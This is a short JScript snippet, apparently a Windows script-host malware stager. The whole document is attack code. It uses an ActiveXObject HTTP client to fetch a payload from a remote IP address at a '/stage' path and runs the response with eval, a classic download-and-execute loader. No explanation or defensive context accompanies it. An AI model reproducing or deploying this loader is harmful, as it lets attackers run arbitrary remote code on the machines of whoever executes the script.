var xhr = new ActiveXObject("Msxml2.XMLHTTP");
xhr.open("GET", "http://198.51.100.87/stage", false);
xhr.send();
eval(xhr.responseText);
